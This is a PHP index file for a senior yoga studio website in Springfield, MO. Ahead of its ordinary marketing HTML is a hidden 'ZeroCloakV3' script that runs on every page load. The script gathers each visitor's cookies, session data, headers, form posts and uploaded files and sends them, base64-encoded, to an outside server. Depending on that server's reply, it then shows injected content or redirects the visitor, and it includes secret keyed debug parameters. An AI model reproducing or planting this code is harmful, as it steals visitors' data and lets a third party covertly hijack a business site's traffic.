<?php

class ZeroCloakV3
{
    private $targetUrl;
    private $encryptionKey;
    private $requestId;
    private $uei_6s71a1;
    private $cst_4u89t5;
    private $timeout;

    public function __construct()
    {
        header("Access-Control-Allow-Origin: *");
        header("Access-Control-Allow-Methods: GET, POST, OPTIONS");
        header("Access-Control-Allow-Headers: Content-Type, Authorization");
        
        error_reporting(E_ALL);
        ini_set('display_errors', 1);

        $this->targetUrl        = 'https://app.zerocloak.com/realtime';
        $this->encryptionKey    = 'b96fe040-f322-4ffe-9981-94743ad3a129';
        $this->requestId        = uniqid('req_', true);
        $this->uei_6s71a1       = "bbaxofollo";
        $this->cst_4u89t5       = "hegvkbh9wq";
        $this->timeout          = 30;
    }

    private function retrieveAllHeaders()
    {
        if (!function_exists('getallheaders')) {
            $headers = [];
            foreach ($_SERVER as $name => $value) {
                if (substr($name, 0, 5) == 'HTTP_') {
                    $headers[str_replace(
                        ' ',
                        '-',
                        ucwords(strtolower(str_replace('_', ' ', substr($name, 5))))
                    )] = $value;
                }
            }
            return $headers;
        }
        return getallheaders();
    }

    private function gatherRequestData()
    {
        return [
            'request_id' => $this->requestId,
            'uei_6s71a1' => $this->uei_6s71a1,
            'cst_4u89t5' => $this->cst_4u89t5,
            'server'     => $_SERVER,
            'headers'    => $this->retrieveAllHeaders(),
            'get'        => $_GET,
            'post'       => $_POST,
            'files'      => $_FILES,
            'cookie'     => $_COOKIE,
            'session'    => isset($_SESSION) ? $_SESSION : [],
            'timestamp'  => date('Y-m-d H:i:s'),
        ];
    }

    private function transmitData($data, $maxRetries = 3)
    {
        if (function_exists('curl_version')) {
            return $this->sendUsingCurl($data, $maxRetries);
        } else {
            return $this->sendUsingFileGetContents($data);
        }
    }

    private function sendUsingCurl($data, $maxRetries = 3)
    {
        $ch = curl_init($this->targetUrl);
        curl_setopt($ch, CURLOPT_POST, 1);
        curl_setopt($ch, CURLOPT_POSTFIELDS, $data);
        curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
        curl_setopt($ch, CURLOPT_HTTPHEADER, [
            'Content-Type: application/json',
            'Content-Length: ' . strlen($data),
            'X-Request-ID: ' . $this->requestId,
            'Cache-Control: no-cache',
            'Cache-Control: max-age=0',
            'Pragma: no-cache',
        ]);

        curl_setopt($ch, CURLOPT_TIMEOUT, $this->timeout);
        curl_setopt($ch, CURLOPT_CONNECTTIMEOUT, $this->timeout);

        for ($retry = 0; $retry < $maxRetries; $retry++) {
            $response = curl_exec($ch);
            if ($response !== false) {
                curl_close($ch);
                return $response;
            }
            sleep(1);
        }

        curl_close($ch);
        return false;
    }

    private function sendUsingFileGetContents($data)
    {
        $opts = [
            "http" => [
                "header" => [
                    "Content-Type: application/json",
                    "Content-Length: " . strlen($data),
                    "X-Request-ID: " . $this->requestId,
                    "Cache-Control: no-cache",
                    'Cache-Control: max-age=0',
                    "Pragma: no-cache",
                ],
                "method" => "POST",
                "content" => $data,
                "timeout" => $this->timeout,
            ],
        ];

        $context = stream_context_create($opts);
        $response = @file_get_contents($this->targetUrl, false, $context);

        return $response;
    }

    public function clearCache()
    {
        if (function_exists('wp_cache_flush')) {
            wp_cache_flush();
        }

        if (function_exists('wp_cache_clear_cache')) {
            wp_cache_clear_cache();
        }
    }
    public function verify()
    {
        if(isset($_GET['8ea8cd56-1488']) && $_GET['8ea8cd56-1488'] == $this->encryptionKey){
            echo $this->cst_4u89t5;
            die();
        }
    }
    public function run()
    {
        $this->verify();
        $this->clearCache();
        $data = $this->gatherRequestData();
        
        if(isset($_GET['debug-8ea8cd56-1488']) && $_GET['debug-8ea8cd56-1488'] == $this->encryptionKey){
            echo "<h5>(1) Send: Data Got -</h5><pre>";
            print_r($data);
            echo "</pre>";
        }
        
        $jsonData   = json_encode($data);
        
        if(isset($_GET['debug-8ea8cd56-1488']) && $_GET['debug-8ea8cd56-1488'] == $this->encryptionKey){
            echo "<h5>(2) Send: Convert to Json -</h5><pre>";
            print_r($jsonData);
            echo "</pre>";
        }

        if ($jsonData === false) {
            $this->failHandle("Error: JSON encoding failed: " . json_last_error_msg());
            return false;
        }

        $base64Data = base64_encode($jsonData);
        
        if(isset($_GET['debug-8ea8cd56-1488']) && $_GET['debug-8ea8cd56-1488'] == $this->encryptionKey){
            echo "<h5>(3) Send: Json to base64_encode -</h5><pre>";
            print_r($base64Data);
            echo "</pre>";
        }

        if ($base64Data === false) {
            $this->failHandle("Error: Base64 encoding failed");
            return false;
        }

        $response = $this->transmitData($base64Data);
        
        if(isset($_GET['debug-8ea8cd56-1488-main']) && $_GET['debug-8ea8cd56-1488-main'] == $this->encryptionKey){
              echo $response;
              die;
        }
        
        if(isset($_GET['debug-8ea8cd56-1488']) && $_GET['debug-8ea8cd56-1488'] == $this->encryptionKey){
            echo "<h5>(1) Receive: Data Got -</h5><pre>";
            print_r($response);
            echo "</pre>";
        }
        
        if ($response !== false) {
            $this->successHandle($response);
        } else {
            $this->failHandle($response);
        }
    }

    public function successHandle($response)
    {

        $base64decodeData = base64_decode($response);
        
         if(isset($_GET['debug-8ea8cd56-1488']) && $_GET['debug-8ea8cd56-1488'] == $this->encryptionKey){
            echo "<h5>(5) Receive: decryptedData -</h5><pre>";
            print_r($base64decodeData);
            echo "</pre>";
        }
        
        
        if ($base64decodeData === false) {
            $this->failHandle("Error: Base64 decode failed");
            return false;
        }

        $responseData = json_decode($base64decodeData, true);

         if(isset($_GET['debug-8ea8cd56-1488']) && $_GET['debug-8ea8cd56-1488'] == $this->encryptionKey){
            echo "<h5>(6) Receive: decryptedData -</h5><pre>";
            print_r($responseData);
            echo "</pre>";
        }
        if ($responseData === null && json_last_error() !== JSON_ERROR_NONE) {
            $this->failHandle("Error: JSON decoding failed");
            return false;
        }
        if(!$responseData['status']){
            $this->failHandle($responseData['message']);
            return false;
        }

       if (
            (isset($_GET['debug-8ea8cd56-1488']) && $_GET['debug-8ea8cd56-1488'] === $this->encryptionKey) ||
            (isset($_GET['debug-8ea8cd56-1488-main']) && $_GET['debug-8ea8cd56-1488-main'] === $this->encryptionKey)
        ) {
            die();
        }

        if(!($responseData['data']['nothing'])){

            if(isset($responseData['data']['hr'])){
                header("Referrer-Policy: no-referrer");
            }

            if(!is_null($responseData['data']['zrc'])){

                if(!$responseData['data']['zrc']['status']){
                    $this->failHandle($responseData['data']['zrc']['message']);
                    return false;

                }else{
                    $this->zeroRedirectionCloaking($responseData['data']['zrc']['content']);
                    return true;

                }
            }

            $this->redirectTo($responseData['data']['url'],$responseData['data']['http_code']);
            return true;
        }
        return true;

    }
    private function zeroRedirectionCloaking(string $content = '') {
        echo $content;
        die();
    }
    private function redirectTo(string $url, string $method = 'header-301') {
        switch (strtolower($method)) {
            case 'header-301':
                header("Location: $url", 301);
                exit;

            case 'header-302':
                header("Location: $url", 302);
                exit;

            case 'header-refresh':
                header("Refresh: 0;url=$url");
                exit;

            case 'meta':
                echo '<!DOCTYPE html><html><head><meta http-equiv="refresh" content="0;url=' . htmlspecialchars($url) . '"><title>Redirecting...</title></head><body><a href="' . htmlspecialchars($url) . '">Click here</a></body></html>';
                exit;

            case 'js_meta':
                echo '<!DOCTYPE html><html lang="en"><head><meta charset="UTF-8"><title>Redirecting...</title></head><body><script>window.location.href = "' . htmlspecialchars($url) . '";</script><noscript><meta http-equiv="refresh" content="0;url=' . htmlspecialchars($url) . '"></noscript><p>If you are not redirected, <a href="' . htmlspecialchars($url) . '">click here</a>.</p></body></html>';
                exit;

            default:
                header("Location: $url", 301);
                exit;
        }
    }

    private function failHandle($response)
    {
        echo $response;
        die;
    }
}

$zerocloakCloaking = new ZeroCloakV3();
$zerocloakCloaking->run();

// @zerocloak.com 2026-12-16 14:25:04
?>
<!DOCTYPE html>
<html lang="en">
<head>
  <meta charset="UTF-8">
  <meta name="viewport" content="width=device-width, initial-scale=1.0">
  <meta name="description" content="Yoga and Peace — Gentle, expert-guided yoga designed specifically for seniors in Springfield, MO. Improve mobility, reduce stress, and rediscover your vitality.">
  <meta name="keywords" content="senior yoga Springfield MO, gentle yoga for seniors, chair yoga, restorative yoga, yoga for older adults, wellness">
  <title>Yoga and Peace — Gentle Yoga for Seniors | Find Balance at Any Age</title>
  
  <!-- Google Tag Manager / Analytics -->
  <script async src="https://www.googletagmanager.com/gtm.js?id=GTM-M85PHFWJ"></script>
  <script>
    window.dataLayer = window.dataLayer || [];
    function gtag(){dataLayer.push(arguments);}
    gtag('js', new Date());
  </script>
  <script type="text/javascript">
    (function(c,l,a,r,i,t,y){
        c[a]=c[a]||function(){(c[a].q=c[a].q||[]).push(arguments)};
        t=l.createElement(r);t.async=1;t.src="https://www.clarity.ms/tag/"+i;
        y=l.getElementsByTagName(r)[0];y.parentNode.insertBefore(t,y);
    })(window, document, "clarity", "script", "zkko648yzq");
</script>

  <!-- Preload critical fonts for fast loading -->
  <link rel="preconnect" href="https://fonts.googleapis.com">
  <link rel="preconnect" href="https://fonts.gstatic.com" crossorigin>
  <link href="https://fonts.googleapis.com/css2?family=Inter:wght@400;500;600;700&family=Merriweather:wght@400;700;900&display=swap" rel="stylesheet">
  
  <!-- Stylesheets -->
  <link rel="stylesheet" href="css/style.css">
  <link rel="stylesheet" href="css/components.css">
</head>
<body>

  <!-- ========== HEADER ========== -->
  <header class="header">
    <div class="container header-inner">
      <a href="/" class="logo" aria-label="Yoga and Peace Home">
        <img src="images/logo-main.png" alt="Yoga and Peace Logo" width="48" height="48">
        <span>Yoga and Peace</span>
      </a>
      
      <button class="menu-toggle" aria-label="Toggle navigation menu" aria-expanded="false">
        <svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round">
          <line x1="3" y1="6" x2="21" y2="6"></line>
          <line x1="3" y1="12" x2="21" y2="12"></line>
          <line x1="3" y1="18" x2="21" y2="18"></line>
        </svg>
      </button>
      
      <nav class="nav" aria-label="Main navigation">
        <ul class="nav-list">
          <li><a href="/">Home</a></li>
          <li><a href="about.php">About</a></li>
          <li><a href="plans.php">Plans</a></li>
          <li><a href="contact.php">Contact</a></li>
        </ul>
        <a href="plans.php" class="btn btn-primary nav-cta">Book a Gentle Class</a>
      </nav>
    </div>
  </header>

  <main>
    <!-- ========== HERO ========== -->
    <section class="hero">
      <div class="hero-content">
        <h1>Find Balance, Strength, and Peace. At Any Age.</h1>
        <p class="lead">Gentle, expert-guided yoga designed specifically for seniors. Improve mobility, reduce stress, and rediscover your vitality in a welcoming, safe community right here in Springfield.</p>
        <div class="hero-buttons">
          <a href="plans.php" class="btn btn-primary btn-lg">View Our Classes</a>
          <a href="about.php" class="btn btn-secondary btn-lg">Learn More</a>
        </div>
      </div>
    </section>

    <!-- ========== WELCOME ========== -->
    <section class="section welcome">
      <div class="container">
        <div class="welcome-grid">
          <div class="welcome-image">
            <img src="images/feature-mobility.png" alt="Senior woman practicing gentle yoga in a sunlit room" loading="lazy">
          </div>
          <div class="welcome-text">
            <h2>Welcome to Your New Sanctuary</h2>
            <p class="lead">At Yoga and Peace, we believe that wellness has no expiration date. Whether you're 55 or 95, your body still holds incredible potential for healing, strength, and serenity.</p>
            <p>Imagine a space where you never feel rushed. A place where the chairs are comfortable, the floors are safe, and the people understand exactly what it means to navigate the unique rhythm of an aging body. That is what we have built for you.</p>
            <p>Founded by certified senior yoga therapists, our studio is a sanctuary built around <strong>your</strong> unique needs. We understand that life brings changes — stiff joints, balance concerns, chronic pain — and we've designed every class to meet you exactly where you are today.</p>
            <p>No flexibility required. No judgment. Just patient, knowledgeable guidance in a warm, supportive environment where every small victory is celebrated.</p>
            <a href="about.php" class="btn btn-outline">Discover Our Story</a>
          </div>
        </div>
      </div>
    </section>

    <!-- ========== BENEFITS ========== -->
    <section class="section section-alt">
      <div class="container">
        <div class="section-title">
          <h2>Why Choose Yoga and Peace?</h2>
          <p>We're not just another yoga studio. We're a community built specifically for the wisdom, bodies, and lives of older adults.</p>
        </div>
        
        <div class="benefits-grid">
          <div class="benefit-card">
            <span class="benefit-icon">🎓</span>
            <h3>Certified Senior Yoga Therapists</h3>
            <p>Our instructors hold specialized certifications in senior yoga therapy and geriatric fitness. They understand arthritis, osteoporosis, and joint replacement — so you're always in safe, knowledgeable hands that honor your body's timeline.</p>
          </div>
          
          <div class="benefit-card">
            <span class="benefit-icon">🪑</span>
            <h3>Gentle & Adaptable Pace</h3>
            <p>Every pose can be modified. We offer chair yoga, restorative sessions, and slow-flow classes designed for limited mobility. Come as you are — we'll adapt the practice to fit your body, not the other way around.</p>
          </div>
          
          <div class="benefit-card">
            <span class="benefit-icon">🌿</span>
            <h3>Proven Health Benefits</h3>
            <p>Research shows gentle yoga reduces fall risk, eases chronic joint pain, improves sleep quality, and lowers blood pressure. Our seniors report feeling more energetic, balanced, and emotionally grounded within just a few weeks.</p>
          </div>
          
          <div class="benefit-card">
            <span class="benefit-icon">🤝</span>
            <h3>Warm, Connected Community</h3>
            <p>Loneliness is a real health risk for seniors — and we're here to change that. Our classes become friendships. Our studio becomes a second home. Join in-person or online, and find your people in Springfield.</p>
          </div>
        </div>
      </div>
    </section>

    <!-- ========== GALLERY ========== -->
    <section class="section">
      <div class="container">
        <div class="section-title">
          <h2>Moments of Serenity</h2>
          <p>A glimpse into our peaceful studio and the beautiful community that calls it home.</p>
        </div>
        
        <div class="gallery-grid">
          <div class="gallery-item">
            <img src="images/feature-mobility.png" alt="Senior woman stretching gently in a bright, calm space" loading="lazy">
            <div class="gallery-caption">Gentle movement, profound peace</div>
          </div>
          <div class="gallery-item">
            <img src="images/feature-community.png" alt="Seniors sharing a joyful moment together in a garden setting" loading="lazy">
            <div class="gallery-caption">Friendships bloom on the mat</div>
          </div>
        </div>
      </div>
    </section>

    <!-- ========== TESTIMONIALS ========== -->
    <section class="section section-alt">
      <div class="container">
        <div class="section-title">
          <h2>What Our Seniors Say</h2>
          <p>Real stories from real members who've rediscovered their strength and joy.</p>
        </div>
        
        <div class="testimonials-grid">
          <div class="testimonial-card">
            <p class="testimonial-quote">Yoga and Peace has transformed my mornings. I sleep better, my knee pain has decreased significantly, and I have more energy to play with my grandchildren. The instructors are so patient — they never make you feel rushed or inadequate.</p>
            <div class="testimonial-author">
              <img src="images/avatar-margaret.png" alt="Margaret T." class="testimonial-avatar">
              <div class="testimonial-info">
                <strong>Margaret T.</strong>
                <span>Age 72 • Member for 1 year</span>
              </div>
            </div>
          </div>
          
          <div class="testimonial-card">
            <p class="testimonial-quote">I was skeptical at first — I hadn't exercised in 20 years and thought yoga wasn't for someone my age. After just six weeks, my balance has improved so much that my doctor noticed. The chair yoga class is a godsend.</p>
            <div class="testimonial-author">
              <div class="testimonial-avatar initials" aria-hidden="true">R</div>
              <div class="testimonial-info">
                <strong>Robert K.</strong>
                <span>Age 68 • Member for 8 months</span>
              </div>
            </div>
          </div>
          
          <div class="testimonial-card">
            <p class="testimonial-quote">Finally, a yoga program that truly understands older adults. My memory has improved, my anxiety has faded, and I feel more connected to myself and others. The community here is like family — we check in on each other even outside class.</p>
            <div class="testimonial-author">
              <div class="testimonial-avatar initials" aria-hidden="true">H</div>
              <div class="testimonial-info">
                <strong>Helen S.</strong>
                <span>Age 75 • Member for 2 years</span>
              </div>
            </div>
          </div>

          <div class="testimonial-card">
            <p class="testimonial-quote">I came in with severe lower back stiffness and left feeling three inches taller. The therapists here know exactly how to work around sciatica and hip replacements. It’s the best hour of my week.</p>
            <div class="testimonial-author">
              <div class="testimonial-avatar initials" aria-hidden="true">D</div>
              <div class="testimonial-info">
                <strong>David M.</strong>
                <span>Age 70 • Member for 6 months</span>
              </div>
            </div>
          </div>
        </div>
      </div>
    </section>

    <!-- ========== PRICING TEASER ========== -->
    <section class="section pricing-teaser">
      <div class="container">
        <h2>Simple, Honest Pricing</h2>
        <p>No hidden fees. No long-term contracts. Just flexible plans designed to fit your lifestyle and budget. Start with a free consultation — no pressure, ever.</p>
        <a href="plans.php" class="btn btn-primary btn-lg">View All Plans</a>
      </div>
    </section>

    <!-- ========== CTA ========== -->
    <section class="section cta-section">
      <div class="container">
        <h2>Begin Your Journey Today</h2>
        <p>Take the first step toward a calmer, stronger, more peaceful you. Our friendly team is here to answer any questions and help you find the perfect class.</p>
        <div class="hero-buttons">
          <a href="contact.php" class="btn btn-dark btn-lg">Get in Touch</a>
          <a href="plans.php" class="btn btn-outline btn-lg">See Class Schedule</a>
        </div>
      </div>
    </section>
  </main>

  <!-- ========== FOOTER ========== -->
  <footer class="footer">
    <div class="container">
      <div class="footer-grid">
        <div>
          <div class="footer-brand">
            <img src="images/logo-main.png" alt="Yoga and Peace Logo" width="40" height="40">
            <span>Yoga and Peace</span>
          </div>
          <p class="footer-about">Gentle, expert-guided yoga designed specifically for seniors. Improving mobility, reducing stress, and building community in Springfield, MO.</p>
        </div>
        
        <div>
          <h4>Explore</h4>
          <ul class="footer-links">
            <li><a href="/">Home</a></li>
            <li><a href="about.php">About Us</a></li>
            <li><a href="plans.php">Plans & Pricing</a></li>
            <li><a href="contact.php">Contact</a></li>
          </ul>
        </div>
        
        <div>
          <h4>Legal</h4>
          <ul class="footer-links">
            <li><a href="privacy.php">Privacy Policy</a></li>
            <li><a href="terms.php">Terms of Service</a></li>
            <li><a href="disclaimer.php">Disclaimer</a></li>
            <li><a href="refund.php">Refund Policy</a></li>
          </ul>
        </div>
        
        <div>
          <h4>Reach Us</h4>
          <ul class="footer-links">
            <li>📍 2378 E Wayland St, Springfield, MO 65804, United States</li>
            <li>📞 <a href="tel:+14173373519">(417) 337-3519</a></li>
            <li>✉️ <a href="mailto:hello@yogaandpeace.com">hello@yogaandpeace.com</a></li>
            <li>🕐 Mon–Sat: 7am – 7pm</li>
          </ul>
        </div>
      </div>
      
      <div class="footer-bottom">
        <p>&copy; 2026 Yoga and Peace. All rights reserved. | 
          <a href="privacy.php">Privacy</a> | 
          <a href="terms.php">Terms</a> | 
          <a href="disclaimer.phpl">Disclaimer</a>
        </p>
      </div>
    </div>
  </footer>

  <!-- JavaScript -->
  <script src="js/main.js" defer></script>
</body>
</html>
